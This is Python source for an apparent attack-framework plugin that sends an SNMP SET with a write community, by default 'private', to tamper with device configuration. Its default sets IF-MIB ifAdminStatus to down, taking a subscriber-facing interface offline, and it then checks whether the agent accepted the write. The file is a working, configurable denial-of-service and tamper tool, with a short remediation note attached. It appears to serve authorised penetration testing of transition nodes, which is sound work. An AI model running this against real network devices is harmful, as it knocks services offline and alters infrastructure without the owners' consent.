"""SNMP SET abuse against a transition node (management-plane DoS/tamper).

If a write community is reachable, SNMP SET turns management into attack: flip an
interface to down (IF-MIB ifAdminStatus.<if> = 2), rewrite a config object, or clear state.
This module sends one SET and reads the agent's response: error-status 0 (noError) means
the agent ACCEPTED the write (the one thing the attacker directly observes), while an error
means the object/community is protected. Acceptance is not proof of the operational effect
- a field attacker confirms that separately (a follow-up GET of the object, or the device
going unreachable), since they cannot see the victim's internal state. The default targets
ifAdminStatus, the classic "turn the subscriber-facing interface off" lever; point
``--oid``/``--value`` anywhere."""
from __future__ import annotations

from scapy.asn1.asn1 import ASN1_INTEGER, ASN1_IPADDRESS, ASN1_OID, ASN1_STRING

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.plugins.snmp import _snmp


class SNMPSetAbuse(AttackPlugin):
    id = "snmp-set-abuse"
    name = "SNMP SET abuse (write-community tamper/DoS)"
    category = "snmp"
    aliases = ("snmp-set", "snmp-write")
    description = (
        "Send an SNMP SET with a write community and report whether the agent accepted it "
        "(error-status noError) - e.g. ifAdminStatus=down to drop the subscriber interface."
    )
    survey_ref = "8"
    rfc_refs = ("RFC 3416", "RFC 2863")
    efficacy = (
        "Only where a writable community is accepted and the target OID is writable (RFC 3416); "
        "read-only views, SNMPv3 or VACM ACLs defeat it."
    )
    severity = "high"
    active = True
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("agent", "SNMP agent IPv6 address", default="2001:db8:a::1"),
            PluginOption("community", "write community", default="private"),
            PluginOption("oid", "object to SET (default IF-MIB ifAdminStatus.2)",
                         default="1.3.6.1.2.1.2.2.1.7.2"),
            PluginOption("value", "value to write", default="2"),
            PluginOption("vtype", "value ASN.1 type", default="int",
                         choices=["int", "str", "ip", "oid"]),
            PluginOption("port", "SNMP agent UDP port", default=_snmp.SNMP_PORT, type=int),
            PluginOption("agent-mac", "explicit agent MAC (skips ND resolution)", default=None),
        ]

    def _value(self, ctx: AttackContext):
        raw = ctx.opt("value", "2")
        vtype = ctx.opt("vtype", "int")
        if vtype == "int":
            return ASN1_INTEGER(int(raw))
        if vtype == "ip":
            return ASN1_IPADDRESS(str(raw))
        if vtype == "oid":
            return ASN1_OID(str(raw))
        return ASN1_STRING(str(raw).encode())

    def build(self, ctx: AttackContext) -> list:
        return [_snmp.snmp_set(ctx, ctx.opt("agent", "2001:db8:a::1"),
                               ctx.opt("community", "private"),
                               ctx.opt("oid", "1.3.6.1.2.1.2.2.1.7.2"),
                               self._value(ctx), ctx.opt("agent-mac"),
                               port=int(ctx.opt("port", _snmp.SNMP_PORT)))]

    def sniff_filter(self, ctx: AttackContext) -> str:
        return f"udp and src port {int(ctx.opt('port', _snmp.SNMP_PORT))}"

    def analyze(self, ctx: AttackContext, packets: list) -> list[dict]:
        out: list[dict] = []
        for pkt in packets:
            es = _snmp.response_error(pkt)
            if es is None:
                continue
            out.append({"type": "snmp-set-result", "oid": ctx.opt("oid"),
                        "value": ctx.opt("value"),
                        "accepted": es == 0,
                        "errorStatus": es,
                        "detail": ("agent ACCEPTED the write (error-status noError) - "
                                   "confirm the operational effect with a follow-up GET") if es == 0
                                  else f"refused (error-status {es})"})
        return out

    def remediation(self) -> str:
        return (
            "Never expose a writable SNMP community off the management plane. Prefer "
            "read-only access; for any write, use SNMPv3 authPriv with a VACM write view "
            "limited to the specific objects an NMS legitimately needs."
        )
